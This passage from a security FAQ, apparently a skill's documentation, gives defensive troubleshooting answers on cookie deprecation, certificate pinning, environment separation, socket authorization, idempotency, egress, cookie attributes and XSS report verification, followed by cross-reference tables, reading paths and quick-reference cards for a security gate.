- **Attack class:** violations naming unfamiliar hosts, injected inline scripts with payload-shaped content, or data: URIs arriving with hostile user-agent strings. These are the CSP doing its job -- the injection was attempted and blocked. Route to the monitoring review (A09's mapping in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md)) and check the referenced pages for the sink that made the attempt possible (Q10's audit).
- **Noise class:** extensions, privacy tools, and bots that violate everything. Identify and exclude by pattern; they inflate counts and hide the real signal.
- **The volume guardrail:** sample or aggregate at the collector; cap storage per pattern; alert on *new* patterns rather than on volume -- the first occurrence of a pattern is the event, the ten-thousandth is a count.

**The policy feedback.** The report stream is also the policy's regression detector (Q54's step 6): when it goes quiet after a fix, the fix landed; when it never goes quiet, the exception became permanent and belongs in the policy comment, not the queue.

**Evidence afterwards.** The collector's grouping output with one regression and one attack-class example traced to their outcomes.

### Q90. Third-party cookies are being deprecated and our SSO/embed flows broke -- what replaces them?

**Symptom.** An auth widget inside an iframe lost the session; a vendor checkout embed stopped recognizing the user; browsers with strict tracking protection refuse the third-party cookie.

**The diagnosis.** The flow relied on a third-party cookie set from an embedded cross-origin context -- exactly the mechanism browsers are removing. The control question is which side really needs the identity, because the fix differs.

**The replacement patterns.**

- **First-party handoff:** your server (same origin as the top-level page) holds the session and talks to the vendor server-to-server; the embed receives a short-lived, single-purpose token minted by your backend for that vendor. The browser never needs a third-party cookie; the vendor validates the token over its own TLS.
- **Storage Access API (where justified):** for embeds that genuinely need their own identity (an authenticated vendor widget), the embed can request storage access with a user gesture and a documented justification. This is a deliberate, reviewable opt-in -- Gate H's allow attribute and sandbox review (Q48) covers it -- not a silent fallback.
- **Popups with postMessage:** a first-party popup handles the authentication and posts the result (validated origin, Q48's message rule) back to the opener. More moving parts, but no third-party cookie dependency.
- **Server-side orchestration:** for checkout-class flows, the data that the embed needed from the third-party session moves server-side; the embed becomes presentational.

**The security review that goes with the new pattern.** The minted token is scoped (one vendor, one purpose, short expiry, Q25's entropy), the postMessage handler validates origin and message schema (Q52's payload discipline), and the vendor data flow record (Q65) is updated. Deprecation-forced migrations are where scoping mistakes hide, because the goal is "make it work again".

**Evidence afterwards.** The new flow diagram, the token minting code path, and one traced session across the handoff.

### Q91. Rotating the TLS certificate broke pinned mobile clients -- how do we rotate safely with pinning?

**Symptom.** A certificate renewal (or CA change) caused connection failures on app versions that pin; the web clients are fine.

**The diagnosis.** Pinning that binds to the *leaf certificate* or to a single key turns routine rotation into an outage. Q61's checklist mentioned the rotation runbook; this is the runbook.

**The safe pinning design.**

- **Pin the public key set, not the certificate:** include the current key *and* a backup key (a separate keypair whose private key never deployed) so a leaf replacement with a different CA still matches one of the pins when you re-key.
- **Pin at the intermediate level** where the CA's intermediates are stable and multiple -- a compromise of the model you trust less, but a rotation that never bites; decide this trade-off on the record.
- **Ship pin updates before you need them:** the app carries a pin set with more than one entry and the ability to update it; the new pin ships in a release *before* the rotation event, and the old pin remains valid through the transition window.

**The rotation procedure when clients are already shipped.**

1. Deploy the new certificate alongside the old (or sequence them) so both validate during the window.
2. Confirm the shipped pins still match at least one live key for every app version in circulation (the fleet matrix: app version x pin x environment).
3. Only after the fleet's minimum app version includes the new pin, retire the old key.
4. Users who never updated are the hard tail: the pin design must include their old pin until the data shows they are gone -- or the pin must have been at a level they never needed to update.

**The honest alternative.** For many apps, platform-default trust plus `usesCleartextTraffic=false` (Q61) and good reporting is the better trade; pinning earns its operational cost only with a specific threat (targeted MITM of a high-value app). Write the decision down either way.

**Evidence afterwards.** The pin set in the shipped config, the fleet coverage matrix, and the rotation rehearsal's timestamps.

### Q92. Staging secrets appear in production (or vice versa) -- how do environments stop leaking into each other?

**Symptom.** A production report of test data (or the reverse: staging calls hitting production APIs with production keys found in a staging container); a debug endpoint open on a production host (R-SEC-47's line firing).

**The root causes and the separations that fix them.**

- **One config file with flags** is the classic source: `if (isProd) ... else stagingKey`. Replace with per-environment injection (Q37's secret manager per environment) so the code never sees values for other environments; the build produces identical artifacts, and the environment supplies the identity.
- **Shared infrastructure with shared credentials:** staging and production talking to the same databases or queues. Separate them at the infrastructure layer, with staging's access to production data explicitly absent -- test data is synthetic (Q41), so there is nothing legitimate to read from production.
- **The environment variable that names its own environment:** each deploy asserts which environment it believes it is, and the infrastructure refuses mismatches (a staging-tagged workload attempting production credentials fails loudly). This turns silent mixing into a visible failure.
- **Debug surfaces:** staging-only endpoints and verbose errors ship because one bundle serves all environments (R-SEC-47). Gate them by the environment assertion above, and verify with the production header dump (Q56's evidence) that they are absent.
- **Blast-radius check:** the same separation covers cross-environment webhooks (Q52: register staging webhook endpoints per environment, or the staging run fires production events).

**The verification.** A matrix test per release: from staging, attempt production-flagged operations (call prod API with staging identity, read prod secrets) and confirm refusal; then the reverse. The matrix result is the evidence line for R-SEC-47 and Q47's configuration hygiene.

**Evidence afterwards.** The environment assertion code path and the matrix test run.

### Q93. WebSockets and server-sent events lose authorization -- how do we keep long-lived connections in check?

**Symptom.** A WebSocket established with a valid token keeps working after the session is revoked; messages flow to a user whose permissions changed mid-stream; the SSE stream leaks data after a role downgrade.

**Why this happens.** The connection authenticated once, at upgrade time; the server treats the socket as authenticated for its whole life. The gate's complete-mediation law (law 5) applies to every message, not only to the handshake.

**The contract for long-lived channels.**

- **Authenticate the handshake** with the same rigor as HTTP requests: token validation (Q22) or session validation, origin checking against the allowlist (Q57's origin discipline -- cross-origin sockets are a thing), and authorization of the *subscribe* request itself.
- **Re-check authorization per message class:** publishing to a room, subscribing to a topic, and admin commands each authorize server-side with current state -- the socket is a transport, not a permission cache.
- **Bind the socket to the session lifecycle:** on logout, session invalidation (Q20), or password change, close sockets for that identity; the client reconnects and re-authenticates. A revocation test with an open socket is the gate evidence.
- **Rate limit per connection:** a socket bypasses per-request middleware, so message rate limits are the socket's own middleware (Q73's cost question applies to messages per second).
- **Backpressure and resource caps:** subscription count per identity, message size caps, and total connection caps per identity -- the abuse surface of a socket is its memory and its fan-out.
- **For SSE:** the same origin/authorization rules on the event stream endpoint, and `no-store` on the responses (Q60) since events are per-user.

**Evidence afterwards.** One revoked-session test with an open socket showing the close, and the per-message authorization call sites.

### Q94. Login works in tests but not for real users with password managers -- what is the browser doing?

**Symptom.** The login form autofills nothing (or fills the wrong fields); 1Password/Bitwarden/iCloud Keychain miss the form; iOS autofill suggests nothing; after an SSO redirect the manager prompts to save wrongly.

**The diagnosis.** Password managers are clients that read markup semantics; tests use synthetic fills, so only real managers reveal the missing semantics. Q32's field contract exists for them.

**The fix checklist, in the order managers actually care about.**

- **Real form semantics:** actual `<form>` element with a submit control; fields as `<input>` with `name` and `id` that are stable across renders -- a manager that cannot anchor to stable attributes guesses, and guessing fails.
- **The autocomplete tokens (Q32):** `current-password` / `new-password` / `one-time-code` / `email` / `tel` on the right fields; the new-password token on change-password forms so managers offer generation, not the old password.
- **One logical form per step of multi-step flows,** each with its own form element; managers key on the form, so a wizard with all fields in one giant form mis-fills.
- **No JS-rewriting of values on submit** (trimming, hashing before send) without telling the manager -- silent value transforms make the saved password wrong on the next visit.
- **SSO and redirect flows:** land the callback on a page whose form carries the same semantics as the original login page, or the manager's save prompt binds to the wrong field; keep the origin consistent so the manager's per-origin store matches.
- **Testing with real managers:** one test pass per release with at least two managers and the OS autofill (iOS/Android), because each interprets edge cases differently -- this is the accessibility-adjacent habit from law 8 in [laws/security-laws.md](../laws/security-laws.md): interfaces that fight users push them to workarounds (passwords in notes) that are security failures.

**Evidence afterwards.** The form markup audit and one autofill demonstration per supported manager.

## 12. Cross-references and reading paths

### 12.1 How the question groups map to the other artifacts

Each FAQ group sits on top of the same four artifacts: the gate areas (S1-S8 in [collestro-secure.md](../../collestro-secure/SKILL.md)), the rule ranges (R-SEC-01 to R-SEC-60 in [rules/security-rule-catalog.md](../rules/security-rule-catalog.md)), the laws (1-15 plus the collision chapter in [laws/security-laws.md](../laws/security-laws.md)), and the worked cases (01-12 in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md)). The table is the one-glance map; use it when a question here needs the full contract behind it.

| Group | Questions | Gate areas | Rules | Laws most involved | Cases |
|---|---|---|---|---|---|
| Gate operation | Q1-Q9 | All, S8 | R-SEC-01 to R-SEC-06 (surface) | All, esp. 15 and 16 | Index table |
| Injection | Q10-Q17 | S1 | R-SEC-07 to R-SEC-14 | 2, 9, 11 | 01, 02, 03, 06 |
| Authentication and sessions | Q18-Q27 | S4 | R-SEC-15 to R-SEC-22 | 5, 8, 12 | 04, 05, 08, 09, 12 |
| Forms and inputs | Q28-Q36 | S4 | R-SEC-23 to R-SEC-30 | 8, 9, 11, 12 | 03, 04, 09 |
| Secrets and data | Q37-Q45 | S3 | R-SEC-31 to R-SEC-36 | 1, 9, 10 | 10 |
| Third-party and supply chain | Q46-Q53 | S2 | R-SEC-37 to R-SEC-42 | 1, 3, 13 | 07 |
| Headers and transport | Q54-Q61 | S5 | R-SEC-43 to R-SEC-48 | 2, 3, 6 | 01 (CSP depth) |
| Privacy | Q62-Q67 | S6 | R-SEC-49 to R-SEC-54 | 1, 8 | -- |
| Abuse and resilience | Q68-Q73 | S7 | R-SEC-55 to R-SEC-60 | 1, 13, 15 | 04, 07 |
| Troubleshooting | Q74-Q94 | Cross-cutting | Cited per question | 15 (process) | Depends on cause |

Where the table says "Gate areas" with several letters, the questions in that group decide the *marks* for those areas; the stack gates in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) decide the per-stack wording. Where it says "--", no case in the library is privacy-specific; the privacy depth lives in the production-controls checklists ([checklists/security-production-controls-part-01.md](../checklists/security-production-controls-part-01.md) onward).

### 12.2 Question index with the artifacts each question touches

The index gives every question its nearest rule(s), its nearest law(s), and -- where one exists -- the case that shows the failure in code. It is the citation helper: a review comment can say "see Q21, R-SEC-18" and the reader lands on both the short answer and the checkable contract.

**Gate operation (Q1-Q9).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q1 | What counts as evidence | R-SEC-02, R-SEC-03 | 15 |
| Q2 | When N/A is honest | R-SEC-01, R-SEC-04 | 2 |
| Q3 | WARN becoming BLOCK | R-SEC-05, R-SEC-06 | 13, 16 |
| Q4 | The S8 report line | R-SEC-06 | 15 |
| Q5 | When the gate runs, and scope | R-SEC-01 | 13 |
| Q6 | Disclosing exceptions | R-SEC-06 | 15 |
| Q7 | Merging multiple gates | R-SEC-03 | 3 |
| Q8 | Which document to reach for | all ranges | 15, 16 |
| Q9 | The "server must still" handoff | R-SEC-03, R-SEC-06 | 5, 12 |

**Injection (Q10-Q17).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q10 | Where data becomes code | R-SEC-07, R-SEC-10 | 9, 11 |
| Q11 | innerHTML conditions | R-SEC-07, R-SEC-13 | 9 |
| Q12 | URL scheme allowlists | R-SEC-09 | 2 |
| Q13 | SQL injection by construction | R-SEC-11 | 11 |
| Q14 | JSON in script blocks | R-SEC-12 | 11 |
| Q15 | User-controlled CSS/SVG/markdown | R-SEC-14 | 11 |
| Q16 | Sanitize at render time | R-SEC-13 | 3 |
| Q17 | Command and query injection beyond SQL | R-SEC-10, R-SEC-11 | 11 |

**Authentication and sessions (Q18-Q27).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q18 | Neutral login errors | R-SEC-15 | 8 |
| Q19 | Rate limiting and lockout | R-SEC-16, R-SEC-55 | 1 |
| Q20 | Session identifier rotation | R-SEC-17 | 5 |
| Q21 | Cookie flags | R-SEC-18 | 2 |
| Q22 | JWT validation set | R-SEC-19 | 5, 12 |
| Q23 | Token storage browser and mobile | R-SEC-31, R-SEC-18 | 10 |
| Q24 | Constant-time comparison | R-SEC-20 | 9 |
| Q25 | CSPRNG for tokens and ids | R-SEC-21 | 9 |
| Q26 | Step-up authentication | R-SEC-22 | 5 |
| Q27 | Password reset flows | R-SEC-21, R-SEC-28 | 8 |

**Forms and inputs (Q28-Q36).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q28 | Server re-validation | R-SEC-23 | 9, 12 |
| Q29 | Strict schema | R-SEC-24 | 11 |
| Q30 | Normalization | R-SEC-25 | 11 |
| Q31 | Length and size limits | R-SEC-26 | 1 |
| Q32 | Password fields | R-SEC-27, R-SEC-33 | 8 |
| Q33 | One-time code fields | R-SEC-28 | 8 |
| Q34 | CSRF contract | R-SEC-29 | 5 |
| Q35 | Idempotency and double submit | R-SEC-30 | 11 |
| Q36 | File uploads | R-SEC-26, R-SEC-35 | 9, 11 |

**Secrets and data (Q37-Q45).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q37 | Where secrets belong | R-SEC-31 | 10 |
| Q38 | Keys in client bundles | R-SEC-31 | 9, 10 |
| Q39 | Rotation schedule and triggers | R-SEC-32 | 10, 14 |
| Q40 | Password hashing parameters | R-SEC-33 | 8 |
| Q41 | Synthetic sample data | R-SEC-31, R-SEC-49 | 9 |
| Q42 | Logging discipline | R-SEC-31, R-SEC-52 | 10 |
| Q43 | Storage bucket defaults | R-SEC-35 | 2 |
| Q44 | Deletion reaching every copy | R-SEC-36 | 15 |
| Q45 | Encryption keys at rest | R-SEC-34 | 6, 10 |

**Third-party and supply chain (Q46-Q53).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q46 | Dependency contract | R-SEC-37, R-SEC-39 | 13 |
| Q47 | Pinning and SRI | R-SEC-38, R-SEC-37 | 3, 13 |
| Q48 | iframes and widgets | R-SEC-40 | 1 |
| Q49 | Analytics and fonts | R-SEC-05, R-SEC-38 | 13 |
| Q50 | Dependency alert triage | R-SEC-41 | 14 |
| Q51 | Abandoned packages | R-SEC-39 | 14 |
| Q52 | Webhook authentication | R-SEC-42 | 5 |
| Q53 | Vendor SDK trust | R-SEC-39, R-SEC-40 | 3 |

**Headers and transport (Q54-Q61).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q54 | Strict CSP and migration | R-SEC-44 | 3 |
| Q55 | HSTS commitments | R-SEC-43 | 6 |
| Q56 | Baseline headers | R-SEC-45 | 3 |
| Q57 | CORS configuration | R-SEC-46 | 12 |
| Q58 | Content type on downloads | R-SEC-45, R-SEC-48 | 2 |
| Q59 | TLS settings beyond https | R-SEC-43 | 6 |
| Q60 | Caching as security | R-SEC-48 | 5 |
| Q61 | Mobile transport hardening | R-SEC-43, R-SEC-47 | 2 |

**Privacy (Q62-Q67).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q62 | Collect the minimum | R-SEC-49 | 1 |
| Q63 | Consent enforced in code | R-SEC-50 | 8 |
| Q64 | Export and erasure paths | R-SEC-51 | 15 |
| Q65 | Vendor data flows | R-SEC-52 | 13 |
| Q66 | Dark patterns list | R-SEC-50 | 8 |
| Q67 | Stricter contexts | R-SEC-49, R-SEC-50 | 1, 8 |

**Abuse and resilience (Q68-Q73).**

| Q | Topic | Nearest rules | Nearest laws |
|---|---|---|---|
| Q68 | Error classes in the UI | R-SEC-55 | 8, 15 |
| Q69 | Hostile input survival | R-SEC-55, R-SEC-24 | 9 |
| Q70 | Third-party degradation | R-SEC-57 | 3 |
| Q71 | Clickjacking | R-SEC-44, R-SEC-45 | 2 |
| Q72 | Timers, listeners, observers cleanup | -- (S7 line) | 1 |
| Q73 | Modeling abuse cases | R-SEC-58, R-SEC-59 | 13 |

**Troubleshooting (Q74-Q94).** Each troubleshooting question cites its cause-side questions; the artifacts follow from there. The nearest-rule column lists the rule whose verification the fix must satisfy.

| Q | Symptom | Fix anchored in | Nearest rules |
|---|---|---|---|
| Q74 | CSP broke the app | Q54 | R-SEC-44 |
| Q75 | CORS errors | Q57 | R-SEC-46 |
| Q76 | Session churn | Q20, Q21, Q23 | R-SEC-17, R-SEC-18 |
| Q77 | Mixed content | Q55, Q59 | R-SEC-43 |
| Q78 | Headers missing at the edge | Q56 | R-SEC-45 |
| Q79 | JWT pitfalls | Q22, Q23 | R-SEC-19 |
| Q80 | Dependency alert runbook | Q50 | R-SEC-41 |
| Q81 | Scanner false positives | Q46 | R-SEC-41 |
| Q82 | Secrets already committed | Q39 | R-SEC-32 |
| Q83 | Validation blocking users | Q29, Q30 | R-SEC-24, R-SEC-25 |
| Q84 | Webhook signature in production | Q52 | R-SEC-42 |
| Q85 | OTP and reset mail vanishing | Q27, Q19 | R-SEC-28 |
| Q86 | Rate limiter punishing users | Q19 | R-SEC-16 |
| Q87 | MFA recovery without a bypass | Q26 | R-SEC-22 |
| Q88 | Upload type checks failing | Q36 | R-SEC-26, R-SEC-35 |
| Q89 | CSP report flooding | Q74 | R-SEC-44 |
| Q90 | Third-party cookie deprecation | Q48, Q52 | R-SEC-40 |
| Q91 | Certificate pinning rotation | Q61 | R-SEC-43 |
| Q92 | Environments leaking | Q37 | R-SEC-47 |
| Q93 | Socket authorization | Q20, Q73 | R-SEC-55 |
| Q94 | Managers cannot autofill | Q32 | R-SEC-27 |
| Q95 | Back-button double submit | Q35 | R-SEC-30 |
| Q96 | Third-party unreachable in production | Q65, Q70 | R-SEC-05 |
| Q97 | Cookie present, API unauthorized | Q21, Q57 | R-SEC-18 |
| Q98 | Security report not reproducing | Q10, Q81 | R-SEC-07 |

### 12.3 Reading paths

The FAQ is searchable by question, but five recurring readers have five different first pages. Each path below names where to start and where to stop; none of them requires reading all ninety-eight questions.

**The engineer running the gate for the first time.** Start at Q1 (evidence), Q2 (honest N/A), and Q4 (the S8 line) -- they are the marking rules. Then Q5 and Q7 (scope and merging), then run the applicable stack gate from [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) with the marking convention fresh. When a line fails, jump to that area's group in sections 3 through 10; the failing line's rule ID in the stack gate matches the rules column of the index in 12.2. Finish by writing the S8 line and checking it against Q4's slots.

**The reviewer citing rules in comments.** Skim 12.2's index first -- it maps question numbers to rule IDs, and the rule files carry the verification methods. In the body, Q8 explains when to cite the rule versus the FAQ versus the case library. The habits worth internalizing: cite by ID, link by path, and never restate the contract in the comment (the contract is versioned; restatements drift).

**The person triaging a production incident.** Start at the symptom index in 12.5; each symptom maps to a troubleshooting question with a diagnosis sequence. The incident notes should carry the question's evidence line ("one captured failing delivery walked through the fix") as the closure criterion. If the incident turns out to be an attack rather than a bug, the response materials in [../../collestro-ship.md](../../collestro-ship/SKILL.md) take over and the FAQ stays the fix-side reference.

**The handover to a backend or platform team.** Q9 is the whole handover: collect the "server must still" obligations as you gate, write them into the S8 line, and name each obligation's owner in the delivery reply. The receiving team's first read is the same list; the second read is the rule range behind each obligation (12.1's table row for your group).

**The privacy lead.** Sections 9 (Q62-Q67) and the privacy rows of the index; then the production controls ([checklists/security-production-controls-part-02.md](../checklists/security-production-controls-part-02.md)) for session, storage, and retention depth, and the vendor-flow record from Q65 for each integration in flight. Q67's stricter contexts are the section to re-read whenever a children, health, or financial feature enters the backlog.

**The new team member.** Read sections 1 and 2 top to bottom (how the gate thinks), then the group that matches your current task, then stop. The FAQ is deliberately shallow per question; the deep materials are one link away, and the reading path is: FAQ for the shape, rule for the contract, law for the reason, case for the failure.

### 12.4 Which document answers which class of question

The skill's documents divide cleanly by the question being asked. When a question arrives, this table routes it; when two rows both seem to fit, the more specific file wins and the FAQ keeps the short operational version.

| The question sounds like... | Read first | Then, if needed |
|---|---|---|
| "Is this delivery safe to hand over?" | [collestro-secure.md](../../collestro-secure/SKILL.md), the gate | The applicable stack gate |
| "What exactly must be true, and how do I prove it?" | [rules/security-rule-catalog.md](../rules/security-rule-catalog.md) | The rule's verification in CI |
| "Why is this rule a BLOCK at all?" | [laws/security-laws.md](../laws/security-laws.md) | The collision chapter for trade-offs |
| "What does the failure look like in code?" | [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) | The case's residual-risk section |
| "How do I do this in Express / Next.js / Django / Android?" | The gate A-H section in [checklists/security-gate-expanded.md](../checklists/security-gate-expanded.md) | The evidence pack for that gate |
| "The tool flagged something -- is it real?" | This FAQ, Q80-Q81 | The scanner's suppression syntax |
| "It broke in production after we hardened it" | This FAQ, section 11 | The fix-side question it cites |
| "What are the twenty checks beyond the gates?" | [checklists/20-advanced-exploit-checks.md](../checklists/20-advanced-exploit-checks.md) | The exploit's rule citations |
| "What do scanners actually look for?" | [sources/security-tooling-repos.md](../sources/security-tooling-repos.md) | The tool's config in CI |
| "What must still happen outside the code?" | Q9 in this FAQ | The S8 slot rules in the stack gate, section 12 |
| "How do I threat-model this feature?" | [references/threat-model.md](../references/threat-model.md) | The STRIDE worked example in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) |
| "Which OWASP category is this?" | [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) | ASVS level selection for the audit |
| "How does the six-layer defense apply here?" | [workflows/6-layer-security-playbook.md](../workflows/6-layer-security-playbook.md) | The layer's rule citations |
| "Mobile depth -- anti-RE, keystore, hardening?" | [references/application-security-and-anti-re.md](../references/application-security-and-anti-re.md) | Gate E lines in the stack gate |
| "Front-end depth behind Gates B and G?" | [references/frontend-checklist.md](../references/frontend-checklist.md) | Q54-Q58 in this FAQ for the headers |

### 12.5 Symptom index for section 11

The symptom column is written the way it arrives in a support channel or a standup; the question column is the diagnosis sequence. Symptoms inside the same question are grouped into one row.

| As reported | Question |
|---|---|
| "Blank page / missing scripts after the CSP deploy" | Q74 |
| "Refused to execute inline script" in console | Q74, Q54 |
| "CORS policy" errors in the browser console | Q75, Q57 |
| "Works in Postman, fails in the browser" | Q75 |
| "Users stuck in a login loop" | Q76, Q21 |
| "Cookie disappears after SSO redirect" | Q76 |
| "Sessions never expire / logout does not work" | Q76, Q20 |
| "Mixed content warnings" | Q77, Q55 |
| "Scanner says headers are missing, config looks right" | Q78, Q56 |
| "Users cannot log out fully / revoked users still work" | Q79, Q20 |
| "Refresh storms after idle" | Q79 |
| "CI blocked by a dependency alert" | Q80, Q50 |
| "The scanner flags our test fixtures as secrets" | Q81 |
| "A key was committed to git" | Q82, Q39 |
| "Real users rejected by signup validation" | Q83, Q29, Q30 |
| "Webhook signatures pass locally, fail in production" | Q84, Q52 |
| "Reset / OTP emails do not arrive" | Q85, Q27 |
| "Office blocked by rate limiter" | Q86, Q19 |
| "User lost their second factor" | Q87, Q26 |
| "Valid file rejected on upload" | Q88, Q36 |
| "CSP report collector flooded" | Q89, Q74 |
| "SSO or checkout embed lost its session" | Q90, Q48 |
| "Certificate rotation broke the mobile app" | Q91, Q61 |
| "Staging secrets found in production" | Q92, Q37 |
| "Socket still alive after logout" | Q93, Q20 |
| "Password manager does not fill our form" | Q94, Q32 |

### Q95. The back button resubmits the form and the user gets charged twice -- why did idempotency not save us?

**Symptom.** After a successful payment (or any state change), navigating back and resubmitting creates a duplicate: two charges, two records, one confused user.

**The diagnosis.** Q35's idempotency key is generated per *request*, not per *logical action*. The back button replays the POST with the same body, and if the client generates a fresh key on each submit -- or sends none and relies on "the server looked fine" -- the server sees a new operation. The other variant: the key exists but is scoped to the session and the retry came from a different session (support retrying for the user).

**The fix stack, all four layers.**

- **Key per logical action:** the key is created when the user begins the operation (entered the payment screen), stored in the screen's state, and reused across retries and back-button replays within that action's lifetime.
- **Server-side deduplication window:** the server records the key with the outcome and answers replays with the recorded result (Q35's contract), long enough to cover the back-button timescale -- minutes to hours, not seconds.
- **Redirect after POST (PRG) for form flows:** the POST lands on a redirect to a read-only confirmation page; the back button then hits a GET, not a resubmittable form. PRG is not a security control -- it is the UX that stops the *attempt*; the idempotency key stops the *effect* when the attempt still happens.
- **Disable-while-pending plus confirmation:** the submit control disables during flight and the destructive action confirms first (S6's plain-words rule) -- these reduce duplicate attempts; they do not replace the key.

**The test.** Replay the exact POST (same key, same body) twice against staging: one execution, two identical responses. Then replay without the key: rejected or treated as a new action, per the endpoint's documented contract -- both are fine, silence is not.

**Evidence afterwards.** The key-scoping code path and the replay test output.

### Q96. The integration works locally but production cannot reach the third-party API -- what is the egress story?

**Symptom.** A vendor API call times out in production while working on the developer machine; the error is a network failure, not an HTTP error from the vendor.

**The diagnosis.** Production egress is a controlled surface (law 13: the surface grows monotonically, and the network boundary is part of it): corporate proxies, cloud security groups, private-link setups, and firewall allowlists all filter outbound calls. Local development talks straight to the internet and proves nothing about the production path.

**The fix and the review habit.**

- **Inventory the egress:** every third-party host the code calls is in the dependency inventory (R-SEC-05) with the environment that must reach it; the allowlist at the boundary mirrors that inventory. Q49's justification habit applies to outbound calls as much as inbound scripts.
- **Verify with the smallest probe first:** from the production network, `curl -v` to the host -- DNS resolves, TCP connects, TLS handshakes; where it stops names the blocking layer (security group, proxy policy, DNS).
- **Proxy behavior matters:** some corporate proxies intercept TLS; certificate pinning (Q91) and some vendor SDKs fail on interception even when the allowlist permits the host. Decide deliberately between interception and pass-through for each vendor class.
- **Timeouts and degradation:** the call has an explicit timeout (Q70) so the failure mode is a bounded error, not a hanging request pool -- the hang is what turns an egress mistake into an outage.
- **The document it belongs in:** the vendor record from Q65 carries the endpoints and regions; the egress allowlist cites it, so a vendor migration updates both.

**Evidence afterwards.** The probe output from the production network and the allowlist diff that admitted the host.

### Q97. The session cookie is set, but the API says unauthorized -- which attribute is lying?

**Symptom.** The browser shows the session cookie in storage; every API call returns 401 or 403; login worked moments ago.

**The cause catalog, in the order to check.**

- **Path attribute too narrow:** the cookie was set with `Path=/auth` (or the login endpoint's path); the API at `/api` never receives it. Session cookies get `Path=/` unless the design says otherwise, on the record (Q21's baseline).
- **Domain mismatch:** the cookie is bound to `app.example.com` while the API lives on `api.example.com`; or it was set for the apex while the app runs on a subdomain. Host-only cookies (no Domain attribute) stay on the exact host -- decide the cookie's host scope deliberately and document it (Q57's subdomain-trust decision is the same decision).
- **Secure flag versus http in one hop:** an internal call or health check over http in a mixed configuration; or a service worker or fetch path that accidentally downgrades (Q59's mixed content).
- **SameSite tripping the fetch:** a cross-origin API call with `credentials: 'include'` while the cookie is `SameSite=Strict` -- the cookie stays in the jar for cross-site subrequests. `Lax` plus a same-site API origin, or the CORS-consistent origin pair (Q57), is the fix.
- **The token-side variant:** the request carries an Authorization header whose token expired or whose audience is wrong (Q22) -- check the 401's body: "invalid session" versus "token expired" are different doors.
- **The cache-side variant:** a cached 401 response served for the authenticated request (Q60's no-store discipline on error responses).

**The debug pass.** Application panel: read the cookie's Domain, Path, Secure, SameSite, and expiry; network panel: confirm the request URL's origin matches the cookie's scope and that `Cookie` appears in the request headers. The mismatch is visible in one comparison.

**Evidence afterwards.** The cookie's attribute dump next to the failing request's headers, and the corrected attribute set.

### Q98. A security report claims XSS on a page, but we cannot reproduce it -- how do we verify responsibly?

**Symptom.** A researcher (or a scanner, or a customer) reports script execution on a page; the team's own attempts do not reproduce it.

**The verification discipline.** Treat the report as a hypothesis to test, not as noise to dismiss -- the misrepresentation risk cuts both ways (Q81's suppression discipline applies to reports, not only to tool findings).

1. **Extract the claim precisely:** which page, which parameter or storage location, which sink, which payload, which browser. Vague reports get one clarifying round; after that, work from what is written.
2. **Check the sink inventory:** does the page have any of Q10's paths with data that could carry the payload? Grep the page's bundle for the sink functions and trace each to its data source. No reachable sink means the claim cannot hold as stated -- record that reasoning.
3. **Reproduce with the claim's own conditions:** the exact browser, the exact input path (some reports depend on referrer, storage state, or a stale cache), the sanitized variant, and the WAF/proxy path. Scanner reports often describe an old deploy; the changelog answers that.
4. **Test the fixed-behavior boundary:** if a sanitizer or CSP is between the input and the sink, verify the bypass claim specifically against that control's version -- a bypass that worked before the upgrade is historical, not open (Q16's render-time discipline makes upgrades matter).
5. **Write the outcome on the record:** reproduced (fix and case-library citation), not-reproduced-with-reasoning (the sink inventory attached), or needs-more-information (the specific missing conditions listed). All three are findings; the fourth -- "closed as cannot reproduce" with no reasoning -- is the one that fails reviews later.

**The disclosure-path note.** If the report came from an external researcher, the response follows the process in [../../collestro-ship.md](../../collestro-ship/SKILL.md)'s incident materials: acknowledge, give a status, and deliver the outcome with the same evidence discipline the S8 line uses.

**Evidence afterwards.** The verification note with its sink inventory and reproduction attempts -- one artifact, whether the verdict is fixed or refuted.

### 12.6 Quick cards

Four cards for the wall or the PR description: marking, severity, the S8 line, and the evidence minimums. Each compresses a section of the deep materials; the links are where the full rules live.

**Card A -- marking a gate line.**

```text
PASS  -> evidence named on the line is produced (or better). "Looks fine" is not a mark.
FAIL  -> one sentence saying what was found. FAIL is the finding; severity, owner, date follow.
N-A   -> the honest N/A test (Q2) passes AND the evidence line names why the surface is absent.
Evidence -> a header dump, a zero-hit grep, a config file, a test run, a screenshot someone can re-run.
See: checklists/security-gate-expanded.md section 3.
```

**Card B -- severity.**

```text
BLOCK -> not safe to hand over. Fix, or do not ship. Exceptions do not apply.
WARN  -> fix or disclose with owner + date. Repeats on one theme escalate (Q3).
NOTE  -> record in the report or backlog. No block.
Context -> WARN classes escalate to BLOCK for production deliverables (S5) and stricter contexts (Q67).
See: collestro-secure.md workflow step 3-4.
```

**Card C -- the S8 line.**

```text
SECURITY: passed <gates/areas> | exceptions: <list with owner+date or "none"> | server must still: <obligations>
- One line per delivery, however many gates ran (Q7).
- BLOCK failures never live in exceptions (Q4).
- The exceptions slot is where honesty lives; empty-but-unfixed is misrepresentation (Q4).
- Detail goes in the attached evidence pack, not in the line.
See: checklists/security-gate-expanded.md section 12.
```

**Card D -- the evidence minimums.**

```text
- One artifact per FAIL-adjacent claim: dump, grep, config, test, or re-runnable screenshot (Q1).
- The evidence pack per gate (route inventory, header dump, audit output, sample log line) satisfies most lines at once.
- An evidence pack that cannot be produced is itself a finding (Q1).
- Sample log lines are scrubbed (Q42); sample data is synthetic (Q41).
See: checklists/security-gate-expanded.md section 3.3.
```

### 12.7 Reverse rule index: all sixty rules and where this FAQ touches them

